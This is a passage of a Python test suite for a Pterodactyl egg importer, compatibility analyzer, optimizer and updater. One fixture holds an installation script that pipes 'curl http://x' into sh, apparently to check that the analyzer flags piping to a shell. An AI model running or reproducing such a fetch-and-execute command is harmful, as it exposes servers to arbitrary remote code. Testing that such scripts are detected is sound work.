        repo.fail_fetch = True
        failed = importer.import_from_repository("paper")
        assert not failed.success and "Repository error" in failed.message

    def test_import_from_repository_metadata_error(self):
        entries = [make_entry("paper")]
        repo = FakeRepository(entries, {})
        importer = EggImporter(FakeApiClient(), repo, auto_approve=True)  # type: ignore[arg-type]
        result = importer.import_from_repository("paper")
        assert not result.success and "fetch egg metadata" in result.message

    def test_check_compatibility_variants(self):
        importer = EggImporter(FakeApiClient(), FakeRepository(), auto_approve=True)  # type: ignore[arg-type]
        v2 = make_egg()
        assert importer.check_compatibility(v2, "v2").status is CompatibilityStatus.COMPATIBLE
        custom = make_egg(
            docker_images={"Custom": "ghcr.io/example/custom:1"},
            variables=[{"name": "Mode", "env_variable": "MODE", "field_type": "select", "rules": "nullable"}],
        )
        assert importer.check_compatibility(custom, "v2").status is CompatibilityStatus.NEEDS_MIGRATION
        assert importer.check_compatibility(make_egg(docker_images={}), "v2").status is CompatibilityStatus.COMPATIBLE
        v1_egg = make_egg(meta={"version": "PTDL_v1"})
        assert importer.check_compatibility(v1_egg, "v2").status is CompatibilityStatus.INCOMPATIBLE
        assert importer.check_compatibility(v2, "v1").status is CompatibilityStatus.INCOMPATIBLE
        unsupported = importer.check_compatibility(v2, "v9")
        assert unsupported.status is CompatibilityStatus.INCOMPATIBLE
        assert any("Unsupported panel version" in i for i in unsupported.issues)

    def test_find_existing_egg_helpers_and_validator(self, tmp_path: Path):
        existing = {"attributes": {"id": 7, "name": "Paper 1.20.4"}}
        api = FakeApiClient(eggs_by_nest={1: [existing]})
        importer = EggImporter(api, FakeRepository(), auto_approve=True)  # type: ignore[arg-type]
        assert importer.find_existing_egg("Paper 1.20.4") == 7
        assert importer.find_existing_egg("Missing") is None
        assert importer.find_existing_egg_details("Paper 1.20.4")["nest_id"] == 1

        valid = EggValidator.validate_json(json.dumps(make_egg_dict()))
        assert valid["valid"]
        invalid = EggValidator.validate_json("{not json")
        assert not invalid["valid"]
        assert not EggValidator.validate_json("[]")["valid"]
        file_ok = tmp_path / "egg.json"
        file_ok.write_text(json.dumps(make_egg_dict()), encoding="utf-8")
        assert EggValidator.validate_file(file_ok)["valid"]
        assert not EggValidator.validate_file(tmp_path / "missing.json")["valid"]


# ---------------------------------------------------------------------------
# Compatibility analyzer
# ---------------------------------------------------------------------------


class TestEggCompatibility:
    def test_v2_compatible_egg(self):
        report = EggCompatibilityAnalyzer(make_egg()).analyze("v2")
        assert report.panel_version == "v2"
        assert report.status is CompatibilityStatus.COMPATIBLE
        assert report.issues == []

    def test_v2_detects_legacy_images_scripts_variables_features(self):
        metadata = make_egg(
            meta={"version": "PTDL_v1"},
            docker_images={"Java 8": "quay.io/pterodactyl/core:java-8"},
            startup="java -XX:+UseConcMarkSweepGC -jar server.jar",
            variables=[
                {"name": "Mode", "env_variable": "mode-select", "field_type": "select", "rules": "nullable"},
                {"name": "Memory", "env_variable": "MEMORY", "field_type": "number", "rules": "nullable"},
                {"name": "Mode2", "env_variable": "mode-select", "field_type": "text", "rules": "nullable"},
            ],
            features=["java_version"],
            scripts={
                "installation": {
                    "script": "#!/bin/ash\ncurl http://x | sh\n",
                    "container": "ubuntu:22.04",
                    "entrypoint": "python",
                }
            },
            description="Server without version",
            config={"files": "{}", "startup": '{"done": "ready"}', "logs": "not-json", "stop": "stop"},
        )
        report = EggCompatibilityAnalyzer(metadata).analyze("v2")
        assert report.status is CompatibilityStatus.INCOMPATIBLE
        assert any("PTDL_v1" in issue for issue in report.issues)
        assert any("Duplicate env_variable: mode-select" in issue for issue in report.issues)
        assert any("legacy image" in w for w in report.warnings)
        assert any("deprecated JVM flag" in w for w in report.warnings)
        assert any("no enum values" in w for w in report.warnings)
        assert any("min/max values" in w for w in report.warnings)
        assert not any("No installation script defined" in w for w in report.warnings)
        assert any("Pipe to shell" in w for w in report.warnings)
        assert any("may not be v2 compatible" in w for w in report.warnings)
        assert any("Unexpected entrypoint" in w for w in report.warnings)
        assert not any("No Java docker images" in w for w in report.warnings)
        assert any("Logs config is not valid JSON" in w for w in report.warnings)
        assert any("not valid JSON" in w for w in report.warnings)
        assert report.recommendations and report.migration_steps

    def test_v2_flags_startup_optimizations_and_missing_scripts(self):
        metadata = make_egg(
            meta={},
            docker_images={"custom": "ghcr.io/example/custom:latest"},
            startup="java -jar other.jar",
            scripts={"installation": None},
            description="No version here",
            variables=[],
            features=[],
        )
        report = EggCompatibilityAnalyzer(metadata).analyze("v2")
        assert report.status is CompatibilityStatus.NEEDS_MIGRATION
        assert any("does not declare meta.version" in w for w in report.warnings)
        assert any("No recognized yolks" in w for w in report.warnings)
        assert any("No installation script defined" in w for w in report.warnings)
        assert any("UseG1GC" in r for r in report.recommendations)
        assert any("MaxRAMPercentage" in r for r in report.recommendations)

        broken = make_egg(
            meta={"version": "PTDL_v9"},
            docker_images={},
            startup="   ",
            description="Minecraft 1.20.4 server",
            variables=[],
        )
        issues = EggCompatibilityAnalyzer(broken).analyze("v2").issues
        assert any("unsupported metadata version" in i for i in issues)
        assert any("No docker images" in i for i in issues)
        assert any("Startup command is empty" in i for i in issues)

    def test_v2_java_version_recommendation(self):
        metadata = make_egg(
            description="Minecraft 1.20.4 paper server",
            docker_images={"Java 17": "ghcr.io/pterodactyl/yolks:java_17"},
            variables=[],
        )
        report = EggCompatibilityAnalyzer(metadata).analyze("v2")
        assert any("recommend Java 21" in r for r in report.recommendations)

    def test_v1_analysis(self):
        legacy = make_egg(
            meta={"version": "PTDL_v1"},
            docker_images={"Java 8": "quay.io/pterodactyl/core:java"},
            startup="java -jar server.jar",
            variables=[],
        )
        report = EggCompatibilityAnalyzer(legacy).analyze("v1")
        assert report.panel_version == "v1"
        assert report.status is CompatibilityStatus.NEEDS_MIGRATION
        assert any("end-of-life" in w for w in report.warnings)
        assert report.issues == []

        v2_egg = make_egg(scripts={"installation": {"script": "echo PTDL_v2", "container": "c", "entrypoint": "ash"}})
        report = EggCompatibilityAnalyzer(v2_egg).analyze("v1")
        assert report.status is CompatibilityStatus.INCOMPATIBLE
        assert any("PTDL_v2" in i for i in report.issues)
        assert any("ghcr.io" in w for w in report.warnings)

    def test_migration_helper(self):
        v1 = make_egg_dict(meta={"version": "PTDL_v1"})
        v1.pop("scripts", None)
        v1["script"] = "echo install"
        v1["docker_images"] = ["pterodactyl/java:17"]
        mig = EggMigrationHelper.migrate_metadata(v1)
        assert mig["meta"]["version"] == "PTDL_v2"
        assert mig["scripts"]["installation"]["script"] == "echo install"
        assert mig["scripts"]["installation"]["container"] == "ghcr.io/pterodactyl/installers:alpine"
        assert mig["docker_images"] == {"default_0": "pterodactyl/java:17"}
        assert isinstance(mig["config"]["startup"], str)
        assert {"files", "startup", "logs", "stop"} <= set(mig["config"])

        no_script = EggMigrationHelper.migrate_metadata({"name": "x"})
        assert no_script["config"]["startup"] == '{"done": ")"}'
        assert EggMigrationHelper.suggest_docker_image_migration("pterodactyl/java:17") == "ghcr.io/pterodactyl/yolks:java_17"
        assert EggMigrationHelper.suggest_docker_image_migration("unknown/image") is None

    def test_diff(self):
        old = make_egg()
        new = make_egg(
            startup="java -new -jar {{SERVER_JARFILE}}",
            docker_images={"Java 21": "ghcr.io/pterodactyl/yolks:java_21", "Java 22": "ghcr.io/pterodactyl/yolks:java_22"},
            variables=[
                {"name": "Minecraft Version", "env_variable": "MINECRAFT_VERSION", "default_value": "1.21"},
                {"name": "New", "env_variable": "NEW_VAR"},
            ],
        )
        diff = EggDiff.diff(old, new)
        assert diff["startup_changed"] and diff["config_changed"] is False
        assert diff["docker_images"]["added"] == {"Java 22": "ghcr.io/pterodactyl/yolks:java_22"}
        assert diff["docker_images"]["removed"] == {"Java 17": "ghcr.io/pterodactyl/yolks:java_17"}
        assert diff["docker_images"]["modified"] == {}
        assert len(diff["variables"]["added"]) == 1
        assert diff["variables"]["added"][0].env_variable == "NEW_VAR"
        assert diff["variables"]["removed"] == []
        assert len(diff["variables"]["modified"]) == 1


# ---------------------------------------------------------------------------
# Egg Optimizer (Phase 5)
# ---------------------------------------------------------------------------


class TestEggOptimizer:
    def test_java_version_suggestion_checks_image_values(self):
        metadata = make_egg(
            docker_images={"Java 17": "ghcr.io/pterodactyl/yolks:java_17"},
            startup="java -jar {{SERVER_JARFILE}}",
        )
        report = EggOptimizer(metadata).analyze()
        assert report.java_version_analysis is not None
        assert "Java 21" in report.java_version_analysis.recommended_value
        assert report.java_version_analysis.impact == "high"

        good = make_egg(startup="java -jar {{SERVER_JARFILE}}")
        report_good = EggOptimizer(good).analyze()
        assert report_good.java_version_analysis is None
        assert all(s.category != "java_version" for s in report_good.suggestions)

    def test_startup_flags_analysis(self):
        bad = make_egg(startup="java -XX:+UseConcMarkSweepGC -jar server.jar")
        suggestion = EggOptimizer(bad).analyze().startup_flags_analysis
        assert suggestion is not None
        assert suggestion.category == "startup_flags"
        assert suggestion.impact == "high"
        assert "-XX:+UseG1GC" in suggestion.recommended_value
        assert "Aikar" in suggestion.references[0] or "aikar" in suggestion.references[0].lower()

        good_cmd = (
            "java -Xms128M -XX:MaxRAMPercentage=95.0 -XX:+UseG1GC -XX:+ParallelRefProcEnabled "
            "-XX:MaxGCPauseMillis=200 -XX:+DisableExplicitGC -XX:+AlwaysPreTouch -jar server.jar"
        )
        assert EggOptimizer(make_egg(startup=good_cmd)).analyze().startup_flags_analysis is None
        assert EggOptimizer(make_egg(startup="python app.py")).analyze().startup_flags_analysis is None

    def test_startup_flags_builds_from_current_jar(self):
        suggestion = EggOptimizer(make_egg(startup="java -jar {{SERVER_JARFILE}}")).analyze().startup_flags_analysis
        assert suggestion is not None
        assert suggestion.recommended_value.endswith("-jar {{SERVER_JARFILE}}")
        custom = EggOptimizer(make_egg(startup="java -jar custom.jar")).analyze().startup_flags_analysis
        assert custom is not None and "-jar custom.jar" in custom.recommended_value

    def test_docker_image_analysis(self):
        missing = EggOptimizer(make_egg(docker_images={})).analyze().docker_image_analysis
        assert missing is not None and missing.category == "docker_images"

        legacy = EggOptimizer(
            make_egg(docker_images={"Java 8": "quay.io/pterodactyl/core:java-8", "Other": "example/app:latest"})
        ).analyze().docker_image_analysis
        assert legacy is not None
        assert "quay.io/pterodactyl/core:java-8" in (legacy.current_value or "")

        clean = make_egg()
        assert EggOptimizer(clean).analyze().docker_image_analysis is None

    def test_resource_estimates_for_each_category(self):
        paper = EggOptimizer(make_egg()).analyze().resource_estimates
        assert paper["category"] == "minecraft"
        assert paper["subcategory"] == "paper"
        assert paper["recommended"]["players"] == 20
        # Paper: 1024 base + 80/player * 20 = 2624 MB
        assert paper["recommended"]["ram_mb"] == 2624
        assert paper["recommended"]["storage_gb"] == 9.0
        assert paper["minimum"]["ram_mb"] == 1104
        assert paper["maximum"]["ram_mb"] == 9024
        assert set(paper["player_scaling"]) == {"1_players", "5_players", "10_players", "20_players", "32_players", "50_players", "100_players"}
        assert any("Paper" in n for n in paper["notes"])

        steam = EggOptimizer(
            make_egg(name="CS:GO Server", description="Steam game server", docker_images={"steamcmd": "ghcr.io/pterodactyl/steamcmd:latest"})
        ).analyze().resource_estimates
        assert steam["category"] == "steam"
        assert steam["recommended"]["players"] == 32
        assert steam["recommended"]["ram_mb"] == 1024 + 100 * 32
        assert any("Steam" in n for n in steam["notes"])

        app = EggOptimizer(
            make_egg(name="Discord Bot", description="A discord bot application", docker_images={"node": "ghcr.io/pterodactyl/yolks:nodejs_18"})
        ).analyze().resource_estimates
        assert app["category"] == "applications"
        assert app["recommended"]["players"] == 10
        assert app["recommended"]["ram_mb"] == 256 + 20 * 10

        forge = EggOptimizer(make_egg(name="Forge Modpack", description="Forge server 1.20.4")).analyze().resource_estimates
        assert forge["subcategory"] == "forge"
        assert forge["recommended"]["ram_mb"] == 1536 + 100 * 20
        assert any("Forge" in n for n in forge["notes"])

    def test_subcategory_detection(self):
        for name, expected in [
            ("Paper Server", "paper"),
            ("Fabric Server", "fabric"),
            ("Forge Server", "forge"),
            ("Vanilla Server", "vanilla"),
            ("Minecraft Server", "vanilla"),
            ("Something Else", "vanilla"),
        ]:
            metadata = make_egg(name=name, description="A game server")
            assert EggOptimizer(metadata).analyze().resource_estimates["subcategory"] == expected

    def test_minecraft_version_extraction(self):
        with_var = make_egg(
            description="Minecraft server",
            docker_images={"Java 17": "ghcr.io/pterodactyl/yolks:java_17"},
            variables=[{"name": "Ver", "env_variable": "MINECRAFT_VERSION", "default_value": "1.20.4"}],
        )
        assert EggOptimizer(with_var).analyze().java_version_analysis is not None

        latest_var = make_egg(startup="java -jar x.jar", docker_images={"Java 21": "ghcr.io/pterodactyl/yolks:java_21"}, description="Minecraft server", variables=[{"name": "Ver", "env_variable": "MINECRAFT_VERSION", "default_value": "latest"}])
        assert EggOptimizer(latest_var).analyze().java_version_analysis is None

        desc = make_egg(startup="java -jar x.jar", docker_images={"Java 21": "ghcr.io/pterodactyl/yolks:java_21"}, description="Minecraft 1.20.4 server", variables=[])
        assert EggOptimizer(desc).analyze().java_version_analysis is None
        tag = make_egg(startup="java -jar x.jar", docker_images={"mc-1.16.5": "ghcr.io/pterodactyl/yolks:java_8"}, description="Minecraft server", variables=[])
        assert EggOptimizer(tag).analyze().java_version_analysis is None

    def test_startup_optimizer_contains_no_invented_flags(self):
        cmd = StartupOptimizer.optimize_for_minecraft("1.20.4", server_type="paper", max_ram_gb=4)
        assert "--paper-optimizations" not in cmd
        assert "--fabric-optimizations" not in cmd
        assert cmd.startswith("java ") and cmd.endswith("-jar {{SERVER_JARFILE}}")
        assert "-XX:+UseG1GC" in cmd and "-XX:MaxRAMPercentage=95.0" in cmd
        assert StartupOptimizer.optimize_for_minecraft("1.20.4", "fabric") == cmd

        java_app = StartupOptimizer.optimize_for_java_app("com.example.Main", 2, ["-Dfoo=bar"])
        assert "-Dfoo=bar" in java_app and "com.example.Main" in java_app and "-cp {{CLASSPATH}}" in java_app
        assert StartupOptimizer.optimize_for_java_app("Main") == StartupOptimizer.optimize_for_java_app("Main", 4)

    def test_docker_image_optimizer(self):
        suggestions = DockerImageOptimizer.suggest_images(
            make_egg(
                startup="java -jar x.jar",
                variables=[{"name": "Java", "env_variable": "JAVA_VERSION", "default_value": "java_21"}],
            )
        )
        assert "ghcr.io/pterodactyl/yolks:java_21" in suggestions.values()
        node = DockerImageOptimizer.suggest_images(make_egg(name="Node Bot", startup="node index.js", variables=[]))
        assert "ghcr.io/pterodactyl/yolks:nodejs_18" in node.values()
        steam = DockerImageOptimizer.suggest_images(make_egg(name="Steam Game Server", startup="python x.py", variables=[], docker_images={"p": "ghcr.io/pterodactyl/yolks:python_3.11"}))
        assert "ghcr.io/pterodactyl/steamcmd:latest" in steam.values()
        assert DockerImageOptimizer.suggest_images(make_egg(startup="python app.py", variables=[])) != {}
        assert DockerImageOptimizer.suggest_images(make_egg(startup="run-app", variables=[])) == {}


# ---------------------------------------------------------------------------
# Updater
# ---------------------------------------------------------------------------


class RecordingUpdater(EggUpdater):
    def __init__(self) -> None:
        self.sync_calls = 0
        self.check_calls = 0

    async def sync_repository(self):
        self.sync_calls += 1
        return SyncResult([], [], [], [], datetime.now())

    async def check_for_updates(self):
        self.check_calls += 1
        return []


class TestEggUpdater:
    def _updater(self, tmp_path: Path, **kwargs: Any):
        repo_entry = make_entry("paper", updated_at="2026-02-01T00:00:00+00:00")
        metadata = {"paper": make_egg(name="paper")}
        repo = FakeRepository([repo_entry], metadata)
        existing = [{"attributes": {"id": 7, "name": "paper", "updated_at": "2026-01-15T00:00:00+00:00"}}]
        api = FakeApiClient(eggs_by_nest={1: existing})
        updater = EggUpdater(
            api,
            repo,
            cache_file=tmp_path / "updates.json",
            state_file=tmp_path / "state.json",
            **kwargs,
        )
        return updater, api, repo

    def test_check_for_updates_only_installed_and_persists_cache(self, tmp_path: Path):
        updater, _, _ = self._updater(tmp_path)
        updates = asyncio.run(updater.check_for_updates())
        assert [u.egg_name for u in updates] == ["paper"]
        update = updates[0]
        assert update.current_version == "2026-01-15T00:00:00+00:00"
        assert update.latest_version == "2026-02-01T00:00:00+00:00"
        assert update.breaking is False
        assert update.compatibility is not None
        cache_file = tmp_path / "updates.json"
        assert cache_file.exists()
        assert updater.get_pending_updates()[0].egg_name == "paper"

        # Reload from persisted cache
        reloaded, _, _ = self._updater(tmp_path)
        assert reloaded.get_pending_updates()[0].compatibility is not None

        # Corrupt cache ignored
        cache_file.write_text("{broken", encoding="utf-8")
        broken, _, _ = self._updater(tmp_path)
        assert broken.get_pending_updates() == []

    def test_check_for_updates_marks_breaking_and_ignores_uninstalled(self, tmp_path: Path):
        repo_entry = make_entry("paper", updated_at="2026-02-01")
        bad_meta = make_egg(name="paper", meta={"version": "PTDL_v1"})
        repo = FakeRepository([repo_entry, make_entry("not-installed", updated_at="2026-03-01")], {"paper": bad_meta})
        existing = [{"attributes": {"id": 7, "name": "paper", "updated_at": "2026-01-01"}}]
        api = FakeApiClient(eggs_by_nest={1: existing})
        updater = EggUpdater(api, repo, cache_file=tmp_path / "u.json", state_file=tmp_path / "s.json")
        updates = asyncio.run(updater.check_for_updates())
        assert len(updates) == 1
        assert updates[0].breaking is True
        assert updates[0].compatibility is not None and not updates[0].compatibility.compatible

    def test_check_for_updates_skips_metadata_errors_and_missing_api(self, tmp_path: Path):
        updater, _, repo = self._updater(tmp_path)
        repo.metadata = {}
        assert asyncio.run(updater.check_for_updates()) == []

        class BrokenApi(FakeApiClient):
            def request(self, method, path, *, json_body=None, params=None):
                raise RuntimeError("api down")

        updater2 = EggUpdater(BrokenApi(), repo, cache_file=tmp_path / "u2.json", state_file=tmp_path / "s2.json")
        assert asyncio.run(updater2.check_for_updates()) == []

    def test_apply_update_requires_approval_and_overwrites_with_backup(self, tmp_path: Path):
        updater, api, _ = self._updater(tmp_path, auto_approve=False)
        denied = asyncio.run(updater.apply_update("paper"))
        assert not denied.success and "approval required" in denied.message
        assert api.calls("PATCH") == []

        updater2, api2, _ = self._updater(tmp_path / "cfg", auto_approve=True)
        updater2.importer.backup_dir = tmp_path / "backups"
        result = asyncio.run(updater2.apply_update("paper"))
        assert result.success and result.updated_existing
        assert result.backup_path and Path(result.backup_path).exists()
        assert len(api2.calls("PATCH")) == 1

    def test_apply_update_force_and_missing(self, tmp_path: Path):
        repo_entry = make_entry("paper", updated_at="2026-02-01")
        bad_meta = make_egg(name="paper", meta={"version": "PTDL_v1"})
        repo = FakeRepository([repo_entry], {"paper": bad_meta})
        existing = [{"attributes": {"id": 7, "name": "paper", "updated_at": "2026-01-01"}}]
        api = FakeApiClient(eggs_by_nest={1: existing})
        updater = EggUpdater(api, repo, auto_approve=True, cache_file=tmp_path / "u.json", state_file=tmp_path / "s.json")
        updater.importer.backup_dir = tmp_path / "backups"
        blocked = asyncio.run(updater.apply_update("paper"))
        assert not blocked.success and "compatibility issues" in blocked.message
        forced = asyncio.run(updater.apply_update("paper", force=True))
        assert forced.success
        missing = asyncio.run(updater.apply_update("nope"))
        assert not missing.success and "not found" in missing.message
        blank = asyncio.run(updater.apply_update(" "))
        assert not blank.success and "required" in blank.message

    def test_apply_all_updates_filters_and_clears_cache(self, tmp_path: Path):
        repo_entries = [
            make_entry("paper", updated_at="2026-02-01"),
            make_entry("v2broken", updated_at="2026-02-01"),
        ]
        metadata = {"paper": make_egg(name="paper"), "v2broken": make_egg(name="v2broken", meta={"version": "PTDL_v1"})}
        repo = FakeRepository(repo_entries, metadata)
        existing = [
            {"attributes": {"id": 7, "name": "paper", "updated_at": "2026-01-01"}},
            {"attributes": {"id": 8, "name": "v2broken", "updated_at": "2026-01-01"}},
        ]
        api = FakeApiClient(eggs_by_nest={1: existing})
        updater = EggUpdater(api, repo, auto_approve=True, cache_file=tmp_path / "u.json", state_file=tmp_path / "s.json")
        updater.importer.backup_dir = tmp_path / "backups"
        results = asyncio.run(updater.apply_all_updates())
        assert [r.egg_name for r in results] == ["paper", "v2broken"]
        assert results[0].success and not results[1].success  # breaking blocked (force=False)
        assert updater.get_pending_updates()[0].egg_name == "v2broken"  # only successful cleared

        results_critical = asyncio.run(updater.apply_all_updates(filter_critical_only=True))
        assert [r.egg_name for r in results_critical] == ["v2broken"]

    def test_sync_repository_new_updated_removed(self, tmp_path: Path):
        api = FakeApiClient()
        e1 = make_entry("paper", updated_at="2026-01-01")
        e2 = make_entry("vanilla", updated_at="2026-01-01")
        repo = FakeRepository([e1, e2], {})
        updater = EggUpdater(api, repo, auto_approve=True, cache_file=tmp_path / "u.json", state_file=tmp_path / "s.json")
        first = asyncio.run(updater.sync_repository())
        assert {e.name for e in first.new_eggs} == {"paper", "vanilla"}
        assert first.updated_eggs == [] and first.removed_eggs == [] and first.errors == []

        e1_updated = make_entry("paper", updated_at="2026-02-01")
        e3 = make_entry("redis", updated_at="2026-02-01")
        repo.entries = [e1_updated, e3]
        second = asyncio.run(updater.sync_repository())
        assert {e.name for e in second.new_eggs} == {"redis"}
        assert [e.name for e in second.updated_eggs] == ["paper"]
        assert second.removed_eggs == ["vanilla"]

        repo.fail_fetch = True
        failed = asyncio.run(updater.sync_repository())
        assert failed.errors and failed.new_eggs == []

    def test_sync_scheduler_start_stop(self):
        updater = RecordingUpdater()
        scheduler = EggSyncScheduler(updater, interval=timedelta(seconds=0.02))  # type: ignore[arg-type]
        assert not scheduler.running

        async def run():
            await scheduler.start()
            await scheduler.start()  # idempotent
            assert scheduler.running
            await asyncio.sleep(0.08)
            await scheduler.stop()
            await scheduler.stop()  # idempotent
            assert not scheduler.running

        asyncio.run(run())
        assert updater.sync_calls >= 1
        assert updater.check_calls >= 1
        with pytest.raises(ValueError):
            EggSyncScheduler(updater, interval=timedelta(0))  # type: ignore[arg-type]

    def test_update_info_roundtrip(self):
        info = UpdateInfo("paper", "old", "new", ["change"], True, "https://x.test/egg.json")
        assert info.to_dict()["compatibility"] is None
        restored = UpdateInfo.from_dict({"egg_name": "a", "current_version": "1", "latest_version": "2"})
        assert restored.changes == [] and restored.breaking is False and restored.compatibility is None
